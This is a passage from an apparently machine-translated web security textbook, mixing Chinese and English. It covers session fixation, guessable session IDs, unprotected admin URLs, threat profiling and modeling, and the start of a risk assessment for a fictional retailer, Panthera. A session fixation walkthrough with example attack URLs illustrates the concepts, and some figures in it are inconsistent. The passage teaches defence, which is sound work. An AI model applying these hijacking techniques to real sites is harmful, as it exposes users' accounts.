攻击者不会一次性渗透 Web 应用程序。攻击和利用 Web 应用程序是详细且认知性的工作，涉及攻击者的多次试错、有根据的猜测和直觉，最终导致应用程序被利用。如上所述，*信息*是攻击者最大的资产。攻击者总是试图尽可能多地获取有关应用程序的信息，以便在需要时利用其弱点。攻击者的侦察措施包括获取有关 Web 服务器、应用程序服务器、数据库及其版本的信息。除了这些措施外，攻击者还可以向 Web 应用程序输入任意输入以诱导错误条件，如果处理不当，这些错误消息会公开显示给攻击者，攻击者可以从中深入了解 Web 应用程序的代码，这可能导致漏洞利用。

### '/Top10WebConfigVulns' 应用程序中的服务器错误。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_125_0.png)

图 5.6 泄露敏感细节的详细 Web 应用程序错误消息。

输入任意代码以诱导错误条件时，详细的堆栈跟踪、失败的 SQL 语句和调试信息会作为错误页面显示给攻击者，这些信息可用于实施 SQL 注入攻击和其他攻击以利用 Web 应用程序。图 5.6 是应用程序抛出包含敏感信息的详细默认错误消息的截图。

##### 5.4.2.7 身份验证和会话管理缺陷

Web 应用程序必须确保只有拥有有效用户名和密码的用户才能被应用程序识别和验证。会话标识符以 Cookie 的形式用于在用户登录 Web 应用程序期间构建和跟踪用户会话活动。身份验证缺陷和会话管理缺陷在 Web 应用程序中非常常见。开发人员编写自己的会话处理程序，这些处理程序不是随机值，从而导致攻击者能够轻松猜测会话信息，并利用此访问 Web 应用程序中其他用户的账户。例如，如果应用程序为攻击者生成的会话 Cookie 是“0001”，则攻击者可能会篡改它并将值递增到“1002”，从而可能访问另一个用户的会话。在其他一些情况下，应用程序可能在不使现有会话 ID 失效的情况下验证用户，从而允许攻击者访问另一个用户的账户。这种攻击称为会话固定。让我们通过一个示例来探讨会话固定：

- [会话劫持攻击](http://www.securitydocs.com/library/3479)。

攻击者登录应用程序，并将服务器颁发的会话 ID 30000 发送给应用程序的另一个毫无戒心的用户：

```
https://www.vulnerablesite.com/login.jsp?sessionid=3000
```

毫无戒心的合法用户点击链接，被转到易受攻击的 Web 应用程序的登录页面。用户不知道攻击者的意图，将凭据输入登录屏幕，随后应用程序接受带有会话 ID 3000 的请求，因为它被识别为已建立的有效会话。黑客现在完全了解会话 ID，可以访问 https://www.vulnerablesite.com/account.jsp?sessionid=3000 上的用户账户。

会话固定攻击在 Web 应用程序中非常常见，确保通过适当的编码实践防止会话固定攻击至关重要。

##### 5.4.2.8 不受限制的 URL 访问

每个 Web 应用程序都有许多 URL，用于查看信息或在 Web 应用程序上执行操作。在多种情况下，URL 的唯一保护措施是它们不向未经授权的用户展示，但攻击者可能且通常会找到仅供授权用户使用的 URL，并访问这些页面、查看数据并执行可能随后导致 Web 应用程序被攻破的操作。例如，Web 应用程序管理员可能能够访问

```
http://www.vulnerable-site.com/admin/adduser.jsp
```

此页面可能仅供应用程序的管理员用户用于向应用程序添加用户。如果此 URL 未受保护，则攻击者可以执行粗略扫描（通常称为网站爬取），并可能发现未受保护的 URL。在多种情况下，URL 的访问控制不足可能导致 URL 暴露给未经授权的用户。

暴露 URL 给未经授权用户的另一种常见漏洞类型是，多个 Web 应用程序通过 JavaScript 强制实施用户授权。通过禁用 JavaScript 或使用 Web 应用程序代理，未经授权的用户可以执行高权限用户可能执行的所有活动。

需要通过实施强大的身份验证和授权机制来修复不受限制的 URL 访问，以确保 Web 应用程序的敏感 URL 能够通过服务器端机制有效强制执行。

#### 5.4.3 威胁及相关概念的基本理解

威胁可以定义为任何可以识别漏洞并可能利用它的事物。我们已在第 3 章中探讨了威胁的概念。威胁无处不在，始终是我们周围世界的一部分。Web 应用程序也不例外。我们在上一节中探讨了常见的 Web 应用程序攻击，并查看了几种威胁类型。Web 应用程序尤其难以很好地保护，因为它们都暴露在 Web 上。Web 应用程序可能被全世界数百万用户使用。它随时随地对这些用户开放。黑客对这类 Web 应用程序构成威胁。黑客可以利用 SQL 注入和跨站脚本等 Web 应用程序漏洞，获得对应用程序的控制权。他们可以使用 Web 应用程序作为渠道发起针对



Web应用程序的其他用户，从而导致从会话劫持到由XSS蠕虫发起的对另一台用户计算机的完全控制等各种漏洞利用。另一种威胁形式可能是恶意内部人员。假设组织的应用程序管理员对公司敏感信息怀有恶意。如果在不安全的应用程序开发和部署的协助下，该管理员可以将上述信息用于商业目的，例如出售信用卡和个人信息。内部威胁也是当今组织需要认真考虑的问题。根据Gartner的报告，组织内超过60%的安全内部人员会造成数据泄露。在讨论威胁时，应了解以下关键术语：

- Threat actors
- Threat motive
- Threat access
- Threat outcome

##### 5.4.3.1 威胁行为者

Threat actor is the entity that is actually the source of the threat. Threat actor is also called threat agent in several cases. For instance, a hacker finds a stored XSS vulnerability in a public forum and maliciously redirects users to his attacker site using crafted JavaScript. The threat actor or the threat agent in this case is the hacker, as (s)he is the source of the threat. There may be non-human threat actors as well. For instance, even a power outage is considered a threat actor, as it can result in the critical information asset being unavailable for a period of time. With reference to Web applications, the threat actor we will consider will be a human actor, as we are concerned with the protection of Web applications from hackers, malicious users of the application, and insiders.

##### 5.4.3.2 威胁动机

Threat motive is the reason for a threat actor to attack and exploit the system. A threat motive might not always be deliberate or malicious. For instance, a machine operator may accidentally trip over a loose wire of a machine in a factory, causing the machine to stop. This results in unavailability and downtime. Threat motive is only captured for human threat actors and it is either accidental or deliberate.

##### 5.4.3.3 威胁访问

Threat access basically refers to the type of access that the threat agent would have to the critical information asset. For instance, a hacker accesses the Web application over the Internet, via the browser, and then the access has been gained via a network. To explain another scenario, let us assume that a disgruntled employee of an organization with malicious intentions gains access to the organization’s data center and tries to cause a physical security breach to the systems. The threat agent, in this case, is the malicious employee, who gains access to the datacenter via physical means, which is the threat access. With reference to Web applications, our focus will mainly be on the network access, as Web applications are exploited only via network access, either from inside the organization or from outside the organization.

##### 5.4.3.4 威胁结果

Threat outcome is one of the most important concepts in our understanding of threats. Threat outcome refers to the ultimate result of a threat identifying and exploiting a given vulnerability in a system. The outcome of the same revolves around the CIA Triad. When a threat actor exploits vulnerability, the result is always one or more of the following:

- Loss of confidentiality
- Loss of integrity
- Loss of availability

When a hacker gains access to an organization's user database via a SQL injection attack, he will have access to customer details and other sensitive information. This situation is when the hacker (threat actor) gains access to the data via the Internet using a browser (threat access) and steals user details and other sensitive information of customers from the organization's user database, resulting in a loss of confidentiality (threat outcome). Furthermore, if the hacker accesses the database and is able to modify certain values in the database tables, the threat outcome would now amount to loss of integrity. Figure 5.7 explores the relationship between the various Threat relationships.

#### 5.4.4 威胁画像与威胁建模

Understanding threats and their outcomes requires an important set of activities to be performed as part of the risk assessment. A comprehensive understanding of threats and their effects is imperative to develop a clear and effective protection strategy to counter the multifarious threats that might actively exploit vulnerabilities in a Web application, as and when they are identified. The following two processes are essential for a detailed understanding of threats and their outcomes:

### Threats-Conceptual Relationship Model

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_128_0.png)

Figure 5.7 Diagram for understanding concepts of threat analysis.

- Threat profiling
- Threat modeling

##### 5.4.4.1 Threat Profiling

Threat profiling is the process of envisioning threat scenarios. Usually, this is the only process that is followed when performing enterprise risk assessment, but in the case of Web applications, both threat profiling and modeling yield better results as they provide a deep insight into the threat and the attack vectors that may be used to compromise the application.

Threat profiling is the activity performed where several threat scenarios are created for the various threat actors for a given information asset. A threat profile usually captures the following details:

- Asset name
- Threat actor/agent
- Threat access
- Threat motive
- Threat outcome

As part of the threat profiling process for a Web application, we will need to identify the threats from human actors using a network.

Let us explore a simple threat profile. A malicious user of an e-commerce application is able to perform actions on behalf of other users of the application. In this scenario, the asset in question is customer login information, which basically means the customer’s username and password; his account-specific information forms the constituents of the asset. The threat actor in this case is the malicious user, a human outsider. The malicious user accesses the Web application via a browser, over the Internet, essentially meaning that he is using network access, which is the threat access. The threat motive in this case is a deliberate attempt by the malicious user to gain access to other user accounts. The outcome of the threat is that there is a loss of confidentiality, because the malicious user was able to gain access to a different customer’s information and have complete access to the legitimate user’s account. It is not always that humans are the threat actors; with several Web application worms and botnets, there are several cases of self-propagating worms being responsible for Web application attacks.

As we can clearly see from the preceding example, the threat profile has been created with the basic information about the type of threat that might affect adversely the application. To sensitize management and other stakeholders relating to the application, a threat profiling exercise is very beneficial as it creates awareness among the nontechnical stakeholders and sensitizes them to the fact that security is an important consideration for the application. The threat profiles may be tabulated for easy reading as given in Table 5.1.

Threat profiling, while useful for a preliminary understanding of the type of threat and its outcome, is far from adequate while assessing Web application threats. Threat profiling should be done to understand, at a high level, the types of threats that might have an adverse effect on the critical information asset. Management, application owners, or customers who are the key stakeholders in the application development process need to be aware of the types of threats that might hinder the smooth functioning of the Web application. A threat profile conveys to these stakeholders the type of damage that can be caused by a particular threat actor. Threat profiling as an activity is useful to create a preliminary threat scenario for the consumption of nontechnical



### 表 5.1 威胁画像表

| 资产名称 | 威胁行为体 | 威胁访问途径 | 威胁描述 | 威胁动机 | 威胁结果 |
|---|---|---|---|---|---|
| 客户信息 | 恶意应用程序用户（黑客） | 通过互联网——使用网络访问的人类行为体 | 攻击者可以使用该应用程序其他合法用户的用户帐户 | 故意 | 客户信息机密性丢失 |

在应用程序开发过程中的利益相关者，并作为下一流程（即威胁建模）急需的输入

##### 5.4.4.2 威胁建模

威胁建模是Web应用程序安全领域中常用的术语。威胁建模是指制定一种场景，详细探讨利用漏洞的威胁，以将现实主义视角引入威胁分析练习中。就Web应用程序而言，威胁建模是一项高度技术性的练习，建议让应用程序架构师以及具有Web应用程序渗透测试经验的安全专家参与，以确保考虑所有可能的威胁场景，从而使威胁建模练习的有效性渗透到Web应用程序的有效且全面的保护策略中。

让我们探讨威胁画像练习所用示例的威胁建模过程（参见表 5.2）。

### 表 5.2 针对威胁画像的威胁建模：攻击者可使用应用程序合法用户的用户帐户

| 详细威胁场景 | 可能漏洞 | 漏洞利用影响 |
| :--- | :--- | :--- |
| 跨站脚本攻击：恶意用户可能会因为输入验证薄弱/松散而在应用程序中发现跨站脚本漏洞，并可能向应用程序的合法用户发送钓鱼电子邮件，一旦点击，合法用户的会话信息就会暴露给攻击者，攻击者可利用此信息对系统中的用户实施会话劫持攻击。 | 服务器层面输入缺乏适当的输入验证方案 缺乏输出编码 | 中等——攻击者可能能够窃取系统中某些用户的会话，并访问其用户配置文件、密码和交易历史记录，并代表他们执行操作 |
| SQL注入：攻击者可能使用应用程序的输入构造SQL查询，并访问包含用户名和密码的用户数据库，从而使所有用户帐户暴露给攻击者。 | 服务器层面缺乏输入验证方案 缺乏针对数据库的参数化SQL请求 | 高——攻击者可以通过访问数据库来危及整个数据库。不仅敏感数据暴露给攻击者，数据库也可供攻击者使用。这会导致数据库完全被攻破 |
| 会话篡改：攻击者可能能够猜测不同用户的会话ID，并通过会话劫持访问不同用户的用户帐户。 | 缺乏强随机会话标识符 | 中等——攻击者可能能够猜测用户的会话ID，并访问各其他已登录用户的用户会话。一些用户将受到此攻击的影响 |
| 跨站请求伪造：攻击者可能强制已登录用户在不知情的情况下执行请求，从而非法代表用户执行操作。 | 每个请求缺乏随机请求令牌 缺乏输入验证，从而允许跨站脚本 | 中等——攻击者可能能够代表系统中的某些用户执行请求。一些用户将受到此攻击的影响 |

### 5.5 风险缓解策略——制定Web应用程序详细安全需求

对已识别风险的缓解是Web应用程序风险管理流程的主要目标。控制措施需要根据整个风险评估阶段的结果进行设计、开发和实施。风险评估阶段的产出是风险缓解策略和Web应用程序的详细安全需求。风险缓解策略不应与风险缓解阶段混淆，后者是风险管理周期中紧随风险评估阶段之后的阶段，在该阶段中，应用程序开发生命周期的开发和测试阶段会对现有应用程序的风险进行缓解。风险缓解策略是风险评估阶段的产出，它构成了风险缓解阶段中实际风险缓解的输入。风险评估阶段包括识别关键信息资产，以了解需要保护哪些信息。了解应用程序环境和部署架构，以更清晰地了解应用程序类型及其用户。制定安全目标，以了解为Web应用程序实施安全的主要动机和必要性。随后，了解可能对Web应用程序产生不利影响的威胁，并作为威胁建模阶段的一部分创建详细场景。这些详细场景捕获可能帮助威胁场景的潜在漏洞，因为这些漏洞在Web应用程序及其环境中表现出来。

在设计、开发和实施安全功能时，需要考虑一些因素。威胁建模过程对多种威胁场景、其影响以及可能帮助威胁场景的潜在漏洞提供了大量洞察。需要开发安全控制措施来修复在威胁建模过程中识别出的漏洞。除此之外，安全合规性和合同要求也是需要考虑的重要方面。在为Web应用程序设计安全功能时，需要处理安全合规性要求以及合同和/或监管义务，因为组织的竞争力——在某些情况下甚至是生存——取决于对这些合规性要求的遵守情况。此外，在设计应用程序安全控制措施时，还应牢记行业最佳实践。OWASP、NIST、SANS等多个机构为网络、主机和Web应用程序安全制定了多项安全最佳实践。这些最佳实践提供了实际实施视角，将极大地有助于Web应用程序安全功能的开发。

一旦选择了控制措施，就很重要为Web应用程序创建最终的详细安全需求集。这份详细安全需求文档是风险评估阶段的最终交付成果。该文档必须提供将为应用程序实施的详细安全实施和功能的详细信息。这与Web应用程序的需求合并，后者是应用程序开发生命周期的第一阶段。应用程序开发生命周期或SDLC的需求阶段关注待开发Web应用程序的功能性和非功能性需求。功能性需求的制定需要考虑应用程序类型、其预期用途、其运营规模和大小等因素。安全需求构成了应用程序的非功能性需求，并基于应用程序存储、处理或传输的敏感数据类型以及针对该敏感信息的攻击风险。这两组需求构成了Web应用程序的完整需求集，随后根据需求创建应用程序设计，并进一步进入开发阶段。

在应用程序开发生命周期中，任何企业应用程序的变更都是不可避免的。因此，架构师和开发人员有必要重新审视企业应用程序的风险评估，并根据情况更新关键信息资产、威胁和风险缓解策略。风险管理流程与典型的变更管理周期非常契合，在该周期中，对应用程序的任何变更首先会就影响和必要性进行讨论、理解和论证，然后实施和测试。风险管理应纳入变更管理流程，在提出变更需求、评估可行性和了解影响的期间，风险评估流程保持活跃。当变更需要实施、测试和验证时，风险缓解和持续评估将发挥作用。

虽然风险管理对安全极其有益，但有一个单一的不变真理需要理解。无法缓解每一个风险。作为个人，我们往往倾向于相信



环境中存在的每一项风险都可以被缓解。事实远非如此。在某些情况下，必须接受风险，因为其缓解过程涉及多种相互交织的约束。可能成本过高，即缓解风险的成本高于不加缓解的成本。由于第三方施加的约束，某些风险可能无法缓解，而这些第三方的参与对于缓解特定风险是必要的。可能无法快速实现，因为这涉及关键系统的停机时间。风险接受只有在可行的情况下，才应被理解和利用为一种行动方案。通常可以看到，组织选择处理高影响和中等影响的威胁，因为它们性质通常非常严重。低影响威胁不被缓解，或在稍后日期缓解。

### 5.6 现有 Web 应用程序的风险评估

此前，我们讨论过一种可能的场景，即安全性从头开始构建到应用程序中，并根据流程中制定的风险评估和风险缓解计划进行开发和实施。然而，有大量正在运行的 Web 应用程序，其中安全性仍然是一个主要弱点，因为在 Web 应用程序的开发和部署之前，并未考虑上述风险评估和缓解策略。全世界有成千上万这样的组织已在互联网上部署 Web 应用程序，并且需要为这些 Web 应用程序实施安全功能。在这种情况下，风险评估阶段中的现有子流程需要进行微调，以确保风险评估有效且全面。

需要添加到风险评估阶段的流程是漏洞评估。该流程在系统特征分析流程之后，威胁分析流程之前。对于现有 Web 应用程序，需要进行详细的漏洞评估，以便通过手动和自动化的 Web 应用程序漏洞评估将现有 Web 应用程序中的漏洞暴露出来。漏洞评估包括多种手动和自动化流程，其中包括使用 Web 应用程序漏洞扫描器、Web 应用程序代理、爬虫工具，以及访问控制审查、加密实现审查和安全代码审查等手动流程。这些评估方法需要成为漏洞评估阶段的一部分，并且必须确保现有应用程序中出现的漏洞得到妥善评估并暴露出来。这些漏洞在威胁建模阶段使用，安全功能基于此。

这一点已在图 5.8 中突出显示。

### 5.7 总结

风险管理是本章的主要关注领域。我们探讨了为什么 Web 应用程序需要风险管理的原因。我们探索了风险管理的多方面好处，包括安全控制和管理交互的清晰度。我们简要回顾了风险管理周期中涉及的阶段，即风险评估、风险缓解和持续评估，并深入探讨了所有这些流程及其在风险管理周期中的重要性。风险评估阶段已得到解释，我们利用结构化风险评估方法论的原则来理解和评估风险

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_134_0.png)

图 5.8 现有 Web 应用程序的风险评估阶段。

针对 Web 应用程序。我们深入探讨了系统特征分析流程，其中我们识别 Web 应用程序存储、处理或传输的关键信息资产。作为系统特征分析流程的一部分，我们识别了将使用该应用程序的用户类型以及应用程序架构，以帮助我们制定后续安全要求。Web 应用程序的安全策略是下一个讨论话题，我们深入探讨了 Web 应用程序安全策略的各种影响因素。然后我们探索了威胁分析。我们从理解漏洞开始，并深入探讨了几种常见的 Web 应用程序漏洞。威胁画像和威胁建模是威胁分析中的两个流程，有助于理解威胁如何识别漏洞并攻击应用程序。我们深入探讨了各种场景以理解威胁。我们讨论了风险缓解策略的概念，其中 Web 应用程序的详细安全要求是根据识别出的威胁的严重程度以及必要的安全策略和行业最佳实践制定的。Web 应用程序风险评估不仅需要针对未开发的 Web 应用程序进行，对于已开发的 Web 应用程序也同样有用。我们学习了如何为现有 Web 应用程序执行风险评估活动，以及漏洞评估将是实现这一点的关键流程。

## 第 6 章

## 典型电子商务 Web 应用程序的风险评估

本章旨在深入了解典型基于 Web 的电子商务应用程序的风险评估流程。本章将深入探讨风险评估流程，例如关键信息资产识别、威胁画像、影响评估和控制，以及详细安全要求的识别和制定。风险评估基于应用程序的关键性、对敏感信息的暴露、用户基数、交易量、法律要求以及安全漏洞的影响，为需要设计和开发到应用程序中的安全功能提供了清晰度。

### 6.1 Panthera 电子商务应用程序的系统特征分析

#### 6.1.1 关键信息资产识别

关键信息资产识别是 Web 应用程序风险评估流程中的第一步也是最重要的一步。基于关键信息资产，应用程序架构师可以将安全功能设计到应用程序中，这些功能将与相关数据的关键性和敏感性相匹配。关键信息资产识别流程决定了整个风险评估流程的有效性，进而决定了基于风险评估结果构建到 Web 应用程序中的安全功能。

#### 6.1.2 识别关键信息资产的实用技术

信息资产对组织具有巨大价值。信息资产是当今任何组织名称和声誉的关键，如果这些资产的机密性、完整性或可用性以任何方式被破坏，组织的运营和长期业务利益将受到阻碍。

关键信息资产理想情况下应基于组织业务领导和/或运营管理层提供的输入来收集，因为他们是能够根据与组织的经验和专业知识，最有效地识别信息资产关键性的个人。必须利用这些知识，因为关键信息资产识别流程将是一项有效且全面的练习，为随后进行更有效的风险评估提供坚实基础。

需要注意的是，在当前语境下，识别出的关键信息资产是通过适当的 Web 应用程序存储、处理或传输的。组织可能有许多其他信息资产，这些资产可能与 Web 应用程序仅有间接关系，虽然这些信息资产可能在组织风险评估期间被识别，但对于所涉及的 Web 应用程序而言，这些信息资产完全超出范围。

研讨会是创建所涉组织信息资产汇总列表的最有效方式之一。研讨会提供了一个有利于收集各种关键信息资产信息的环境，也非常适合辩论。这一过程类似于企业研讨会中的头脑风暴会议。例如，OCTAVE 方法论规定，需要举行高级管理层、运营管理层和员工研讨会，以便深入了解组织的关键资产。虽然 OCTAVE 是一种企业风险评估的风险评估方法论，但其原则也可以应用于 Web 应用程序。在制定应用程序要求之前，需要就将存储、处理或传输的关键信息类型与管理层或客户进行讨论。在合适的利益相关者之间举办带有头脑风暴会议的研讨会，将确保在与管理层/客户互动过程中揭示关键信息资产的最全面图景。研讨会将有助于利用组织现有知识，以获得关键信息资产的全面图景。利用少数关键个人的正确知识，可以确保充分挖掘组织经验并实现信息资产的全面视图。

如第 5 章所讨论，识别和制定 Web 应用程序关键信息资产列表有三种主要方法：研讨会、问卷和描述表。然而，由于研讨会是识别关键信息资产最有效的技术，本章重点介绍了研讨会方法。

#### 6.1.3 Panthera Web 应用程序的已识别关键信息资产

我们已经探讨了 Panthera 开发电子商务应用程序的需求，安全性是一个重要考虑因素。在本节中，我们将深入探讨 Panthera 想象中的电子商务应用程序将存储、处理或传输的关键信息资产。

Jaguar InfoSolutions（Panthera Retail 的应用程序开发合作伙伴）决定根据阅读 RFP（提案请求，已在第 4 章中讨论）以及与 Panthera 高层管理层的讨论，启动识别关键信息资产的流程。他们已将以下内容识别为电子商务应用程序风险评估范围内的关键信息资产：



- 客户信用卡信息
- 客户信息
- 礼品卡信息
- 库存/存货信息

##### 6.1.3.1 客户信用卡信息

Panthera 的电子商务应用程序接受信用卡作为商品支付方式之一。客户在结账过程中会使用信用卡为所选商品付款。Panthera 的电子商务应用程序随后会将详细信息传输到支付网关。支付网关会向 Panthera 的电子商务应用程序发送带有交易成功/失败指示的请求。如果交易成功，则会记录订单，随后启动订单处理。电子商务应用程序会在存储和传输过程中处理信用卡信息。Panthera 的电子商务应用程序会启动向支付网关传输持卡人信息（包括 CVC2）的操作。Panthera 计划在其数据库中存储持卡人信息（如持卡人姓名、信用卡号和到期日期），以便进行退款和信用卡对账等顺畅操作。Panthera 还观察到，其客户通常使用不同的信用卡进行购买。Panthera 计划提供功能，允许客户存储其信用卡详细信息（如信用卡号，通常称为 PAN 或主账户号、到期日期以及相关支付品牌），并从下拉菜单中选择要使用的卡片。客户只需输入 CVV2/CVC2 即可处理交易。此外，由于 Panthera 正在积极推进 PCI 合规，Panthera 必须意识到信用卡相关信息的重要性，这不仅关乎财务和声誉考量，也关乎商业道德，因为其竞争力、利润率和声誉都受到未能遵守上述安全合规要求的影响。

##### 6.1.3.2 客户信息

Panthera 的电子商务应用程序将方便注册用户从 Panthera 的在线零售商店购买商品。客户信息包括客户的用户名、密码、地址、电话、电子邮件和订单详情。Panthera 的管理层表示，如果没有客户信息，他们将无法开展业务活动。构成客户信息的所有元素都将存储在 Panthera 的电子商务数据库中，并通过互联网以及 Panthera 电子商务管理团队内部进行传输。Panthera 的管理层认为，如果客户信息、联系方式、用户名和密码等详细信息被破坏，则无法完成订单。电子商务应用程序将无法促成客户交易。这将给 Panthera 带来严重的财务和声誉损失。除上述情况外，客户密码的未经授权的披露（违反保密性）会使客户订单信息和联系信息面临攻击者的威胁。作为法律要求，Panthera 确保其客户信息不被未经授权的披露，因为这将触发加州州数据隐私法案 SB-1386，该法案对未能遵守的组织施加某些报告要求和严厉处罚。

订单信息也是客户信息的重要组成部分。Panthera 依赖订单号来确保所订购的产品正确发送给客户。订单号是与订单绑定的不可分割的数据元素，所有查询均基于系统为每个客户订单生成的订单号提出。对该信息的任何修改或破坏都将严重阻碍 Panthera 的运营，因为这将导致客户信心丧失，进而直接转化为 Panthera 的收入损失。

##### 6.1.3.3 礼品卡信息

Panthera 的管理层认为礼品卡是其业务的重要信息资产。Panthera 的客户已知会大量购买礼品卡。这些礼品卡在所有 Panthera 商店均可购买，也可以在线上或零售商店购买。随后，其接收者使用这些礼品卡在 Panthera 商店或网上购买商品。这些礼品卡包含礼品卡序列号和密码，使用时需要输入系统。Panthera 已知提供不同面额和各种额外优惠的礼品卡。如果 Panthera 数据库中礼品卡相关信息的保密性被破坏，将给 Panthera 带来巨大的财务损失，因为对 Panthera 而言，这项礼品卡相关业务活动非常重要。

##### 6.1.3.4 库存/存货信息

第 4 章中拟议电子商务应用程序的 RFP 已突出显示将查看 Web 应用程序库存管理模块的不同类型的用户角色。库存/存货信息涉及通过 Panthera 电子商务应用程序销售的商品及其详细信息。此信息包括库存商品名称、价格、数量以及任何折扣。此信息的完整性对 Panthera 至关重要。如果库存/存货信息的任何元素发生未经授权或错误的修改，公司可能会遭受财务损失。例如，如果不满的员工或外部黑客有权修改（例如）500 GB 便携式硬盘的价格，将其从 129 美元改为 12.9 美元，那么基于网站上显示的价格，该设备将涌入大量订单，而 Panthera 将履行这些订单，蒙受巨大损失。同样，如果畅销产品的名称未经授权被修改，Panthera 将遭受重大损失，因为购物者无法识别该产品，而通常畅销的产品将滞销。

表 6.1 列出了 Panthera 的关键信息资产及其数据元素。

#### 6.1.4 用户角色与关键信息资产访问

Panthera 已在其 RFP 中突出显示了用户类型及其角色。因此，Jaguar 在与 Panthera 管理层和运营利益相关者进一步讨论的基础上，为 Panthera 电子商务应用程序的所有用户准备了一个 _访问控制矩阵_。此访问控制矩阵详细说明了 Panthera 电子商务应用程序用户需要拥有的关键信息资产。在为 Panthera 电子商务应用程序设计身份验证和授权系统时，此信息将至关重要。将由电子商务 Web 应用程序存储、处理或传输的 Panthera 关键信息资产的访问控制矩阵列于表 6.2 中。

| 关键信息资产—数据元素 | 关键信息资产类别 |
| :--- | :--- |
| 客户信用卡信息—主账户号 | 客户信用卡信息 |
| 客户信用卡信息—CVV2/CVC2 | 客户信用卡信息 |
| 客户密码 | 客户信息 |
| 客户姓名、地址和电话号码 | 客户信息 |
| 客户订单号 | 客户信息 |
| 礼品卡序列号 | 礼品卡信息 |
| 礼品卡密码 | 礼品卡信息 |
| 库存商品名称 | 库存/存货信息 |
| 库存商品价格/费率 | 库存/存货信息 |
| 库存商品数量 | 库存/存货信息 |

#### 6.1.5 应用程序部署架构和环境

##### 6.1.5.1 部署环境网络图

Panthera 提供了其位于加利福尼亚州库比蒂诺的数据中心和网络运营中心的基本网络拓扑（图 6.1）。因此，Panthera 建立了两种连接类型以开展日常运营。Panthera 通过私有 MPLS 连接连接到其遍布美国四个州的所有商店。MPLS 连接终止于 MPLS 路由器，然后路由到防火墙，在提供到服务器场的连接之前对流量进行过滤。Panthera 的 POS 应用程序、会计和库存管理应用程序等均位于主数据中心，Panthera 的商店需要连接到主数据中心以访问所有这些信息。

Panthera 与互联网的连接通过两层防火墙和网络流量过滤进行。互联网流量通过互联网路由器连接，第一级网络流量通过集成防火墙和 IPS 设备完成。Panthera 为其公共服务器创建了非军事区（DMZ），电子商务 Web 服务器将托管在 DMZ 中。内部网络区域（基本上由服务器场组成）位于第二个防火墙之后。电子商务数据库服务器将位于服务器场中。Panthera 运营的网络图已在图 6.1 中说明。

##### 6.1.5.2 应用程序架构概述

基于 Panthera 的要求，并在与其管理层和运营利益相关者进一步讨论后，Jaguar 的应用程序架构师绘制了一份基本的应用程序架构图，目的是对新应用程序进行初步了解。




![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_140_0.png)

## 图 6.1 Panthera—高层网络图。

架构及风险评估目的。Panthera 的电子商务应用程序与多个其他设备和应用程序交互以满足其运营需求。

数据库是电子商务应用程序访问的主要资源。数据库将存储电子商务应用程序的事务信息、用户信息和库存信息。

Panthera 还将与支付网关 PayM 进行广泛交互。客户可以选择使用信用卡付款。当客户在电子商务网站上输入信用卡信息并点击提交时，Panthera 的应用程序将把信用卡详细信息传输到支付网关进行授权。支付网关将处理交易，并向电子商务应用程序发送包含批准或拒绝的响应，同时还会发送授权码（如果卡片购买已正式获授权）或拒绝码（如果卡片购买被拒绝）。

电子邮件和消息服务器是 Panthera 电子商务应用程序将交互的另一组系统。Panthera 的应用程序利用电子邮件系统进行用户账户激活、用户验证和账单相关活动等操作。例如，如果用户在 Panthera 的电子商务应用程序上注册账户，将向用户发送一封确认注册的电子邮件。电子邮件还将用于向用户发送在 Panthera 电子商务商店中购买的发票。

Panthera 的电子商务应用程序还需要与组织的礼品卡数据库交互。客户可以使用礼品卡在 Panthera 的电子商务应用程序上进行购买付款。客户必须在应用程序中输入礼品卡号和密码才能付款。礼品卡号和密码将与礼品卡号数据库进行验证，如果被发现有效且基于礼品卡上的美元金额，则将其成功作为购买交易通过。图 6.2 说明了 Panthera 预期的电子商务应用程序的应用程序架构。

## 表 6.2 Panthera 电子商务应用程序用户角色访问控制矩阵

| 用户角色 | 关键信息资产 | 创建权限 | 读取权限 | 更新权限 | 删除权限 |
| :--- | :--- | :--- | :--- | :--- | :--- |
| 注册电子商务用户 | 用户信息—用户名、密码、地址、电话、电子邮件 | 是 | 是 | 是（用户名除外） | 是 |
| | 客户信用卡信息 | 是 | 是（CVV2/CVC2 除外，未存储） | 是（CVV2/CVC2 除外，未存储） | 是（CVV2/CVC2 除外，未存储） |
| 会计/账单团队用户 | 客户信用卡信息—主账户号 | 否 | 是 | 否 | 否 |
| | 客户订单号 | 否 | 是 | 否 | 否 |
| 用户管理团队用户 | 客户信息—用户名、地址、电话、电子邮件 | 否 | 是 | 否 * | 否 |
| | 客户订单信息 | 否 | 是 | 否 * | 否 |
| 产品管理团队 | 库存信息 | 是 | 是 | 是 | 是 |

### 6.2 Web 应用程序的安全策略和要求

我们已探讨安全策略的概念。安全策略是与应用程序关键信息资产的机密性、完整性和可用性相关的目标或指令。安全策略在威胁分析和威胁建模活动中非常有益，因为该活动的输出直接用于威胁分析和威胁建模活动。让我们探讨 Panthera Retail 预期的电子商务 Web 应用程序的安全策略。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_142_0.png)

图 6.2 初步应用程序架构图—电子商务应用程序。

#### 6.2.1 Panthera 的安全策略

在 Jaguar InfoSolutions 为 Panthera 管理层和关键运营利益相关者举办的研讨会期间，还讨论并确定了安全策略。Panthera 针对预期电子商务应用程序的安全目标如下：

- 关键信息资产
- 财务影响
- 安全合规性和法规

##### 6.2.1.1 关键信息资产

Panthera 管理层意识到，保护先前流程中识别的关键信息资产是其最重要的政策目标之一。Panthera 的应用程序将存储、处理和/或传输先前练习中识别的所有关键信息资产。Panthera 的电子商务应用程序正在处理客户信用卡信息、客户联系方式和订单信息等关键和敏感信息。

##### 6.2.1.2 财务影响

Panthera 管理层理解，敏感客户信息或客户信用卡信息泄露将对其业务造成严重的财务和声誉挫折。首先，在得知泄露事件后，客户将不会对 Panthera Retail 保持信任，自然会导致其收入大幅下降；安全泄露的另一个后果，尤其是在信用卡信息泄露的情况下，将是发卡银行和支付品牌对 Panthera 处以的罚款。这些罚款加上客户收入减少，将导致 Panthera 财务、声誉和增长前景出现严重不利状况。防止信息安全泄露，从而防止不利的财务影响，是 Panthera 的关键安全策略目标之一。

##### 6.2.1.3 安全合规性和法规

